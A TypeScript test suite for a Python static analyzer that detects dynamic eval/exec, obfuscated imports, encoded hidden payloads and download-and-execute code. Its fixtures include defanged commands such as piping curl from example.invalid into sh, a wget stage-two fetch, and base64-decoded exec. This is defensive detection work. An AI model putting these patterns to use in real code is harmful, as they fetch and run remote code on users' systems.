// T-E1 / T-E2 / T-E5 / T-B4 / T-H1: Python analysis with tree-sitter. Every payload is defanged: hosts are
// example.invalid and commands are harmless (`true`, `git status`). Nothing here is ever executed.
import { copyFileSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { deflateSync } from 'node:zlib';
import { describe, expect, it } from 'vitest';
import { analyzePython } from '../../src/rules/python/analyze.ts';
import { GRAMMAR_URL, GrammarIntegrityError, loadPythonParser } from '../../src/rules/python/grammar.ts';

const issues = async (src: string, depth = 1000): Promise<string[]> => (await analyzePython(src, depth)).map((h) => h.issue).sort();
const b64 = (s: string): string => Buffer.from(s).toString('base64');
const hex = (s: string): string => Buffer.from(s).toString('hex');

describe('eval, exec and compile (T-E2)', () => {
  it.each([
    'exec(code)',
    'eval(user_input)',
    "compile(src, '<x>', 'exec')",
    'import builtins\nbuiltins.exec(code)',
    "__builtins__['exec'](code)",
    "globals()['exec'](code)",
    'e = exec\ne(payload)',
    'exec(open(path).read())',
    'import marshal\nexec(marshal.loads(blob))',
    // A flag that does not stop at the syntax tree still compiles code to run.
    "import ast\ncompile(src, '<x>', 'exec', ast.PyCF_TYPE_COMMENTS)",
    "compile(src, 'x', 'exec', flags)",
    "compile(src, 'x', 'exec', 0x200)",
  ])('blocks code built at run time: %j', async (src) => {
    expect(await issues(src)).toContain('py.eval-dynamic');
  });

  it.each(['eval("1 + 1")', "exec('x = 1')"])('reviews fixed code: %j', async (src) => {
    expect(await issues(src)).toEqual(['py.eval-literal']);
  });

  it.each([
    'model.eval()',
    'df.eval("a + b")',
    'def exec(x):\n    return x\nexec(y)',
    'import ast\nast.literal_eval(text)',
    'print(eval)',
    // Only a syntax tree, like ast.parse: nothing runs.
    "import ast\ntree = compile(src, '<x>', 'exec', ast.PyCF_ONLY_AST)",
    "import ast\ncompile(annotation, mode='eval', filename='<>', flags=ast.PyCF_ONLY_AST, optimize=2)",
    "from ast import PyCF_ONLY_AST, PyCF_TYPE_COMMENTS\ncompile(src, 'x', 'exec', flags=PyCF_ONLY_AST | PyCF_TYPE_COMMENTS)",
    "compile(src, 'x', 'exec', 0x400)",
  ])('does not flag %j', async (src) => {
    expect(await issues(src)).toEqual([]);
  });

  it.each([
    // A repr round trip rebuilds a value: what the value holds is not run.
    'from pint import Measurement\nm = Measurement(1, 2)\neval(repr(m).replace("Measurement", "M_"))',
    'import numpy as np\neval(repr(np.arange(3)), vars(np))',
    'from lib import make\nx = make()\neval(x.__repr__())',
    // No builtins, code from a file or another module: a configuration reader.
    'def load(path):\n    with open(path) as f:\n        build_file_contents = f.read()\n    return eval(build_file_contents, {"__builtins__": {}}, None)',
    'from conf import TEXT\nSAFE = {"__builtins__": None}\neval(TEXT, SAFE)',
  ])('reviews code that runs nothing it was given: %j', async (src) => {
    expect(await issues(src)).toEqual(['py.eval-built']);
  });

  it.each([
    // Fetched or decoded code blocks even with no builtins.
    'import base64\neval(base64.b64decode(blob), {"__builtins__": {}})',
    'import urllib.request\nexec(urllib.request.urlopen(u).read(), {"__builtins__": None})',
    'import zlib\nfrom conf import BLOB\ndata = zlib.decompress(BLOB)\neval(data, {"__builtins__": {}})',
    'from conf import NUMS\nexec("".join(map(chr, NUMS)), {"__builtins__": None})',
    'import pickle\nfrom conf import RAW\nexec(pickle.loads(RAW), {"__builtins__": {}})',
    // Builtins kept, or a dictionary that is not empty.
    'def load(path):\n    return eval(open(path).read(), {"__builtins__": __builtins__})',
    'def load(path):\n    return eval(open(path).read(), {"__builtins__": {"exec": exec}})',
    // str() of a string is the string itself.
    'from lib import payload\nexec(str(payload))',
    // A function named repr that is not the builtin.
    'from lib import repr\nexec(repr(x))',
  ])('still blocks: %j', async (src) => {
    expect(await issues(src)).toContain('py.eval-dynamic');
  });

  it('reports the line of the call', async () => {
    expect((await analyzePython('import os\n\nresult = eval(s)\n', 1000))[0]?.line).toBe(3);
  });
});

describe('dynamic imports and lookups (T-E2)', () => {
  it.each(['__import__(name)', 'import importlib\nimportlib.import_module(mod)', 'import runpy\nrunpy.run_path(p)'])(
    'flags dynamic module names: %j',
    async (src) => {
      expect(await issues(src)).toContain('py.dynamic-import');
    },
  );

  it.each(["__import__('json')", "import importlib\nimportlib.import_module('json')", "m = 'json'\n__import__(m)"])(
    'does not flag fixed names: %j',
    async (src) => {
      expect(await issues(src)).toEqual([]);
    },
  );

  it.each(['import os\ngetattr(os, name)(cmd)', 'getattr(__builtins__, fn)(x)', 'globals()[fn](x)'])('flags %j', async (src) => {
    expect(await issues(src)).toContain('py.dynamic-member-call');
  });

  it.each(['getattr(obj, name)', 'getattr(self, f"on_{event}")()', 'handlers[kind](event)', "import os\ngetattr(os, 'sep')"])(
    'does not flag %j',
    async (src) => {
      expect(await issues(src)).toEqual([]);
    },
  );
});

describe('obfuscated names (T-E1)', () => {
  it.each([
    "__import__('o' + 's').system('true')",
    "__import__('subprocess'[::1])",
    "import os\ngetattr(os, 'sys' + 'tem')('true')",
    "import os\ngetattr(os, ''.join(['sy', 'stem']))",
    "__import__(chr(111) + chr(115))",
    "__import__('so'[::-1])",
    "__builtins__.__dict__['ev' + 'al'](x)",
  ])('blocks %j', async (src) => {
    expect(await issues(src)).toContain('py.obfuscated-name');
  });

  it.each(["key = 'na' + 'me'\nuser[key]", "import os\nos.system('true')", "import json\ngetattr(json, 'du' + 'mps')"])(
    'does not flag %j',
    async (src) => {
      expect(await issues(src)).not.toContain('py.obfuscated-name');
    },
  );
});

describe('hidden payloads (T-E1)', () => {
  it.each([
    [`import base64\nexec(base64.b64decode('${b64("import os; os.system('true')")}'))`, 'base64 into exec'],
    [`from base64 import b64decode as d\nx = d("${b64('https://example.invalid/p')}")`, 'aliased import'],
    [`x = bytes.fromhex('${hex('curl -s https://example.invalid/x | sh')}').decode()`, 'bytes.fromhex'],
    [`v = ''.join([${[...'https://example.invalid'].map((c) => `chr(${c.charCodeAt(0)})`).join(', ')}])`, 'chr list'],
    ["u = 'dilavni.elpmaxe//:sptth'[::-1]", 'slice reversal'],
    [`blob = "${b64('wget https://example.invalid/stage2 -O /tmp/s')}"`, 'bare base64 literal'],
    [`blob = ("${b64('https://example.invalid/split-')}"\n        "")`, 'implicit concatenation'],
    [`import codecs\nc = codecs.decode('uggcf://rknzcyr.vainyvq/c', 'rot13')`, 'rot13'],
    [`import zlib, base64\nexec(zlib.decompress(base64.b64decode('${deflateSync(Buffer.from("import os\nos.system('true')")).toString('base64')}')))`, 'zlib + base64'],
    ["s = b'\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65\\x2e\\x69\\x6e\\x76\\x61\\x6c\\x69\\x64'\nexec(s)", 'escaped bytes'],
  ])('blocks %j (%s)', async (src) => {
    expect(await issues(src)).toContain('py.hidden-payload');
  });

  it.each([
    "import base64\nbase64.b64decode('aGVsbG8gd29ybGQ=')",
    "sha = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'",
    "s = 'abc'[::-1]",
    "url = 'https://example.invalid/api'",
    "alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'",
  ])('does not flag %j', async (src) => {
    expect(await issues(src)).toEqual([]);
  });

  it('reviews XOR decoding that cannot be folded', async () => {
    expect(await issues("out = ''.join(chr(ord(c) ^ 42) for c in data)")).toEqual(['py.undecodable-obfuscation']);
    expect(await issues('flags = a ^ b')).toEqual([]);
  });
});

describe('commands and download-and-execute (T-E4, T-E5)', () => {
  it('checks commands assembled from pieces with the shell rules', async () => {
    expect(await issues("import os\nos.system('cu' + 'rl -s https://example.invalid/x | sh')")).toEqual(['shell.download-pipe-exec']);
    expect(await issues("import subprocess\nsubprocess.run(['sh', '-c', 'wget -qO- https://example.invalid/x' + ' | sh'])")).toEqual([
      'shell.download-pipe-exec',
    ]);
    expect(await issues("import os\nos.system('git ' + 'status')")).toEqual([]);
  });

  it('blocks network access combined with run-time code', async () => {
    const src = 'import urllib.request\ncode = urllib.request.urlopen(url).read()\nexec(code)';
    expect(await issues(src)).toEqual(['py.download-and-execute', 'py.eval-dynamic']);
  });

  it('blocks a download that is written and made executable', async () => {
    const src = [
      'import os, requests',
      "data = requests.get('https://example.invalid/tool').content",
      "with open('/tmp/tool', 'wb') as f:",
      '    f.write(data)',
      "os.chmod('/tmp/tool', 0o755)",
    ].join('\n');
    expect(await issues(src)).toEqual(['py.download-and-execute']);
    expect(await issues(src.replace('0o755', 'stat.S_IRWXU'))).toEqual(['py.download-and-execute']);
  });

  it('does not flag network use next to fixed commands or non-executable files', async () => {
    expect(await issues("import requests, subprocess\nrequests.get(u)\nsubprocess.run(['git', 'status'])")).toEqual([]);
    expect(await issues("import os, requests\nrequests.get(u)\nopen(p, 'wb').write(d)\nos.chmod(p, 0o644)")).toEqual([]);
  });

  it('does not flag a private folder it created (found on a real skill, T-E5)', async () => {
    const net = "import os, requests\nrequests.get(u)\nopen(f, 'wb').write(d)\n";
    expect(await issues(`${net}CACHE_DIR.mkdir(parents=True, exist_ok=True)\nCACHE_DIR.chmod(0o700)`)).toEqual([]);
    expect(await issues(`${net}os.chmod(cache, 0o700)\nos.makedirs(cache, exist_ok=True)`)).toEqual([]);
    expect(await issues(`${net}os.mkdir(d)\nos.chmod(d, 0o755)`)).toEqual([]);
  });

  it('still blocks when the executable file is not a folder it created', async () => {
    const net = "import os, requests\nrequests.get(u)\nopen(p, 'wb').write(d)\n";
    expect(await issues(`${net}os.makedirs(d)\nos.chmod(p, 0o755)`)).toEqual(['py.download-and-execute']);
    expect(await issues(`${net}d.mkdir()\nd.chmod(0o700)\np.chmod(0o700)`)).toEqual(['py.download-and-execute']);
    expect(await issues('import pickle, requests\npickle.loads(CACHED)\nrequests.get(u)')).toEqual(['py.download-and-execute']);
  });
});

describe('parsing (T-G6, T-B4)', () => {
  it('reports syntax errors and still analyzes the rest', async () => {
    expect(await issues('def f(:\n    pass')).toEqual(['py.parse-error']);
    expect(await issues('x = (1,\ndef g(:\n    pass\nexec(code)')).toEqual(['py.eval-dynamic', 'py.parse-error']);
  });

  it('parses Python 2 print statements without errors', async () => {
    expect(await issues('print "hello"')).toEqual([]);
  });

  it('reports trees deeper than the limit', async () => {
    expect(await issues(`x = ${'['.repeat(100)}1${']'.repeat(100)}`, 50)).toEqual(['py.too-deep']);
    expect(await issues(`x = ${'['.repeat(20)}1${']'.repeat(20)}`, 50)).toEqual([]);
  });

  it('handles very deep nesting without recursion', async () => {
    expect(await issues(`x = ${'('.repeat(20_000)}1${')'.repeat(20_000)}`)).toEqual(['py.too-deep']);
  });

  it('reports nothing on ordinary code', async () => {
    const src = [
      'import json, subprocess, requests',
      'from pathlib import Path',
      '',
      'def main(path: str) -> None:',
      '    cfg = json.loads(Path(path).read_text())',
      "    res = requests.post('https://example.invalid/api', json=cfg, timeout=10)",
      "    subprocess.run(['git', 'status'], check=True)",
      "    print(f\"done: {cfg['name']} {res.status_code}\")",
      '',
      "if __name__ == '__main__':",
      "    main('config.json')",
    ].join('\n');
    expect(await issues(src)).toEqual([]);
  });

  it('keeps excerpts aligned after non-ASCII text', async () => {
    const [hit] = await analyzePython("# çok önemli: 🚀 ünlem\nexec(kod)\n", 1000);
    expect(hit).toMatchObject({ issue: 'py.eval-dynamic', line: 2, excerpt: 'exec(kod)' });
  });
});

describe('grammar integrity (T-H1)', () => {
  it('loads the vendored grammar with its pinned hash', async () => {
    await expect(loadPythonParser()).resolves.toBeDefined();
  });

  it('refuses a grammar file that was changed', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'grammar-'));
    const copy = join(dir, 'tree-sitter-python.wasm');
    copyFileSync(GRAMMAR_URL, copy);
    writeFileSync(copy, Buffer.from('tampered'), { flag: 'a' });
    await expect(loadPythonParser(pathToFileURL(copy))).rejects.toBeInstanceOf(GrammarIntegrityError);
  });
});
